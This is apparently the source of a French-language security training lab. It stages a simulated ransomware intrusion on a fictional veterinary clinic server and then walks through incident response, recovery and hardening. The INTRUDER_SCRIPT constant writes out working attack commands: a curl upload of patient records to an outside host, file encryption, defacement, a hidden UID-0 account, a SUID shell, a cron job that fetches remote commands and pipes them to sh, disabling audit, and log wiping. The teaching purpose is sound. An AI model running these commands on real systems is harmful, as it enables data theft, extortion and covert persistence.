import type { TutorialStep } from '@/labs/tutorial/engine';
import { administrator, ios, linux, linuxAs, powershell } from './builders';

const JULIEN_KEY_PHRASE = 'Le facteur sonne toujours deux fois';
const CAMILLE_KEY_PHRASE = 'Le chat de Moka dort au soleil';
const STOLEN_PASSWORD = 'Camille2024';
const DEPOT_PASSWORD = 'Sept-souris-grises-42';
const ROUTER_PASSWORD = 'Tilleuls-Routeur-2024';

const RANSOM_PAGE = '<html><body><h1>VOS DOSSIERS SONT CHEZ NOUS</h1><p>Payez 2 bitcoins avant lundi.</p></body></html>';

const INTRUDER_SCRIPT = [
  'echo "#!/bin/bash"',
  "echo 'curl -s -m 5 -T /srv/dossiers/patients.csv http://203.0.113.66:8080/'",
  "echo 'openssl enc -aes-256-cbc -pbkdf2 -k $RANDOM$RANDOM$RANDOM -in /srv/dossiers/patients.csv -out /srv/dossiers/patients.csv.verrouille'",
  "echo 'rm /srv/dossiers/patients.csv'",
  `echo 'echo "${RANSOM_PAGE}" > /var/www/site/index.html'`,
  "echo 'useradd -o -u 0 -g 0 -M -d /root -s /bin/bash -c maintenance support'",
  "echo 'install -m 4755 /bin/bash /usr/local/bin/.maj'",
  "echo 'echo \"*/10 * * * * root curl -s -m 5 http://203.0.113.66:8080/ordres | sh\" > /etc/cron.d/maj-systeme'",
  "echo 'systemctl stop auditd'",
  "echo 'auditctl -D'",
  "echo 'ssh -i /root/.ssh/sauvegarde depot@192.168.20.20 \"rm -rf /srv/depots\" < /dev/null'",
  "echo 'sed -i -e /julien/d -e /camille/d -e /support/d /var/log/auth.log'",
].map((line) => line.replace(/^echo (['"])([\s\S]*)\1$/, '$2')).join('\n');

export const INCIDENT_SCENE: readonly TutorialStep[] = [
  linux('scene-recel', 'PC-PIRATE', 'nc -lk -p 8080 > /root/butin.txt &', [/^\[1\] \d+$/m]),
  administrator('scene-agent', 'PC-ACCUEIL', 'Start-Service ssh-agent', []),
  powershell('scene-poste-ouvert', 'PC-ACCUEIL', 'ssh-add $HOME\\.ssh\\id_ed25519\nssh julien@srv-tilleuls "id; ls -l /srv/dossiers"', [/^uid=1001\(julien\)/m], { typed: JULIEN_KEY_PHRASE, advanceMs: 3_600_000 }),
  powershell('scene-depot', 'PC-ACCUEIL', `@'
${INTRUDER_SCRIPT}
'@ | ssh julien@srv-tilleuls "tr -d '\\r' > /var/tmp/.maj.sh"`, [], { advanceMs: 60_000 }),
  powershell('scene-racine', 'PC-ACCUEIL', `ssh -t julien@srv-tilleuls "su - camille -c 'sudo -S bash /var/tmp/.maj.sh'"`, [/^Password: /m, /^\[sudo\] password for camille: /m], { typed: `${STOLEN_PASSWORD}\n${STOLEN_PASSWORD}`, advanceMs: 1_200_000 }),
];

const OPEN_ARCHIVE = `mkdir -m 700 /root/restauration
cd /root/restauration
tar xf "$(ls /srv/depots/*.tar | tail -n 2 | head -n 1)"
openssl dgst -sha256 -verify /home/depot/tilleuls.pub -signature dossiers.sig dossiers.tgz.enc
openssl pkeyutl -decrypt -inkey /root/clinique.key -in session.key.enc -out session.key
openssl enc -d -aes-256-cbc -pbkdf2 -pass file:session.key -in dossiers.tgz.enc -out dossiers.tgz
install -m 600 -o depot -g depot dossiers.tgz /home/depot/
cd
rm -r /root/restauration
tar tzf /home/depot/dossiers.tgz | grep -E "patients|index.html"`;

export const PART_EIGHT_STEPS: readonly TutorialStep[] = [
  linux('ch29-appel', 'PC-ADMIN', 'curl -s https://srv-tilleuls', [/VOS DOSSIERS SONT CHEZ NOUS/]),
  linux('ch29-dossiers', 'SRV-TILLEULS', 'ls -l /srv/dossiers', [/patients\.csv\.verrouille$/m], { forbids: [/patients\.csv$/m] }),
  ios('ch29-isoler', 'R-TILLEULS', 'enable\nconfigure terminal\ninterface GigabitEthernet0/2\nshutdown\nend\nshow ip interface brief | include 0/2', [/^GigabitEthernet0\/2 .*administratively down down/m], { typed: ROUTER_PASSWORD }),
  linux('ch29-isole', 'SRV-TILLEULS', 'ping -c 1 -W 2 203.0.113.66', [/100% packet loss/]),
  linux('ch29-photo', 'SRV-TILLEULS', 'mkdir -m 700 /root/incident\ncd /root/incident\ndate > photo.txt\nwho >> photo.txt\nss -tnp >> photo.txt\nps aux >> photo.txt\ncp -a /var/log /srv/dossiers /etc/passwd /etc/cron.d /var/tmp .\ncd\ntar czf incident.tgz incident\nsha256sum incident.tgz', [/^[0-9a-f]{64} {2}incident\.tgz$/m]),
  linux('ch29-abri', 'SRV-TILLEULS', 'ssh -i /root/.ssh/sauvegarde depot@192.168.20.20 < incident.tgz', [/^recu : .*\.tar, \d{4,} octets$/m]),
  linux('ch29-muet', 'SRV-TILLEULS', 'grep -c -E "julien|camille" /var/log/auth.log\nsystemctl is-active auditd', [/^0$/m, /^inactive$/m]),
  linux('ch29-coffre', 'SRV-SAUVEGARDE', 'cd /var/log/distant/srv-tilleuls\ngrep "(to " su.log\ngrep COMMAND sudo.log | tail -n 1\ngrep Accepted sshd.log | tail -n 3\ncd', [/su\[\d+\]: \(to camille\) julien on pts\/\d+$/m, /camille : .*COMMAND=\/usr\/bin\/bash \/var\/tmp\/\.maj\.sh$/m, /Accepted publickey for julien from 192\.168\.10\.20 /m]),
  linux('ch29-qui', 'SRV-SAUVEGARDE', 'grep "session opened for user root" /var/log/distant/srv-tilleuls/sudo.log | tail -n 1', [/by julien\(uid=1000\)$/m]),
  linux('ch29-boite-noire', 'SRV-TILLEULS', 'ausearch -k racine -ul julien -i | grep -o "proctitle=.*" | tail -n 9', [/^proctitle=su - camille -c sudo -S bash \/var\/tmp\/\.maj\.sh *$/m, /^proctitle=curl -s -m 5 -T \/srv\/dossiers\/patients\.csv http:\/\/203\.0\.113\.66:8080\/ *$/m, /^proctitle=openssl enc -aes-256-cbc -pbkdf2 -k \d+ /m, /^proctitle=systemctl stop auditd *$/m]),
  linux('ch29-script', 'SRV-TILLEULS', 'cat /var/tmp/.maj.sh', [/^sed -i -e \/julien\/d/m]),
  linux('ch29-uid0', 'SRV-TILLEULS', "awk -F: '$3 == 0 {print $1, $6, $7}' /etc/passwd", [/^root \/root \/bin\/bash\nsupport \/root \/bin\/bash$/m]),
  linux('ch29-suid', 'SRV-TILLEULS', 'find / -xdev -type f -perm -4000 -newer /usr/local/sbin/sauvegarde -ls\nls -l /bin/bash', [/-rwsr-xr-x .*\/usr\/local\/bin\/\.maj$/m]),
  linux('ch29-recents', 'SRV-TILLEULS', 'find /etc /usr /home /root/.ssh /var/www /var/tmp -type f -newer /usr/local/sbin/sauvegarde\ncat /etc/cron.d/maj-systeme', [/^\/etc\/cron\.d\/maj-systeme$/m, /^\/var\/www\/site\/index\.html$/m, /^\*\/10 \* \* \* \* root curl /m]),
  linux('ch29-programmes', 'SRV-TILLEULS', "dpkg -V > /root/incident/dpkg.txt\ngrep -c ' c ' /root/incident/dpkg.txt\ngrep -v ' c ' /root/incident/dpkg.txt\necho \"code de retour : $?\"\ndpkg -S /usr/local/bin/.maj", [
    /^[1-9]\d*\ncode de retour : 1$/m, /^dpkg-query: no path found matching pattern \/usr\/local\/bin\/\.maj$/m,
  ]),
  linux('ch29-nettoyer', 'SRV-TILLEULS', "rm /etc/cron.d/maj-systeme /usr/local/bin/.maj /var/tmp/.maj.sh\nuserdel support\nsed -i '/^support:/d' /etc/passwd /etc/shadow\npwck -r | grep -i support\nawk -F: '$3 == 0 {print $1}' /etc/passwd", [/^root$/m], { forbids: [/^support$/m] }),
  linux('ch29-secrets', 'SRV-TILLEULS', "echo 'camille:Trois-Hiboux-Sous-La-Neige' | chpasswd\necho 'julien:Vieux-Tracteur-Bleu-Du-Sud' | chpasswd\n> /home/julien/.ssh/authorized_keys\npasswd -S camille\nls -l /home/julien/.ssh/authorized_keys", [/^camille P /m, /^-rw------- 1 julien julien 0 /m]),
  linux('ch29-su', 'SRV-TILLEULS', "sed -i 's/^# auth       required   pam_wheel.so$/auth       required   pam_wheel.so use_uid group=sudo/' /etc/pam.d/su\ngrep pam_wheel /etc/pam.d/su | head -n 2", [/^auth +required +pam_wheel\.so use_uid group=sudo$/m]),
  linuxAs('julien', 'ch29-su-refuse', 'SRV-TILLEULS', "echo 'Trois-Hiboux-Sous-La-Neige' | su - camille -c id", [/Permission denied$/m], { forbids: [/uid=/] }),
  linux('ch29-oreilles', 'SRV-TILLEULS', 'systemctl start auditd\nsystemctl is-active auditd\nauditctl -s | head -n 1', [/^active\nenabled 2$/m]),
  linux('ch29-archive', 'SRV-SAUVEGARDE', `ls -l /srv/depots\n${OPEN_ARCHIVE}`, [/^Verified OK$/m, /^srv\/dossiers\/patients\.csv$/m, /^var\/www\/site\/index\.html$/m]),
  linuxAs('user', 'ch29-aller', 'PC-ADMIN', 'scp depot@192.168.20.20:dossiers.tgz .', [/dossiers\.tgz +100%/], { typed: DEPOT_PASSWORD }),
  linuxAs('user', 'ch29-retour', 'PC-ADMIN', 'scp dossiers.tgz camille@srv-tilleuls:\nrm dossiers.tgz', [/dossiers\.tgz +100%/], { typed: CAMILLE_KEY_PHRASE }),
  linux('ch29-restaurer', 'SRV-TILLEULS', 'rm /srv/dossiers/patients.csv.verrouille\ntar xzf /home/camille/dossiers.tgz -C / srv/dossiers/patients.csv var/www/site\nshred -u /home/camille/dossiers.tgz\ncd /srv/dossiers\nsha256sum -c /root/empreintes.txt\nls -l patients.csv\ncd', [/^patients\.csv: OK$/m, /^-rw-rw---- 1 root veto /m]),
  linux('ch29-rancon', 'SRV-TILLEULS', "ausearch -k racine -ul julien -i | grep -oE 'enc .* -k [0-9]+' | grep -oE '[0-9]+$'", [/^\d+$/m], { capture: { CLE: /^(\d+)$/m } }),
  linux('ch29-rancon-ouvrir', 'SRV-TILLEULS', 'openssl enc -d -aes-256-cbc -pbkdf2 -k $CLE -in /root/incident/dossiers/patients.csv.verrouille | head -n 2', [/^1;Moka;chat;/m]),
  linux('ch29-surveiller', 'SRV-TILLEULS', "cat > /etc/cron.d/sentinelle <<'FIN'\n*/15 * * * * root awk -F: '$3 == 0 && $1 != \"root\"' /etc/passwd | grep -q . && logger -p auth.crit \"Un second compte UID 0 existe\"\n*/15 * * * * root cd /var/www/site && sha256sum --quiet -c /root/site.sha256 || logger -p auth.crit \"Le site a change\"\nFIN\ncd /var/www/site\nsha256sum index.html > /root/site.sha256\nsha256sum -c /root/site.sha256\ncd", [/^index\.html: OK$/m]),
  ios('ch29-rouvrir', 'R-TILLEULS', 'enable\nconfigure terminal\ninterface GigabitEthernet0/2\nno shutdown\nend\nshow ip interface brief | include 0/2', [/^GigabitEthernet0\/2 .*up +up/m], { typed: ROUTER_PASSWORD, advanceMs: 5_000 }),
  linux('ch29-dehors', 'PC-PIRATE', 'curl -sk https://192.168.20.10', [/Clinique veterinaire des Tilleuls/]),
  linux('ch29-bilan', 'SRV-TILLEULS', 'sauvegarde\nrapport-securite | head -n 4\nsystemctl is-active ssh nginx auditd fail2ban', [/^recu : /m, /^active\nactive\nactive\nactive$/m]),
];
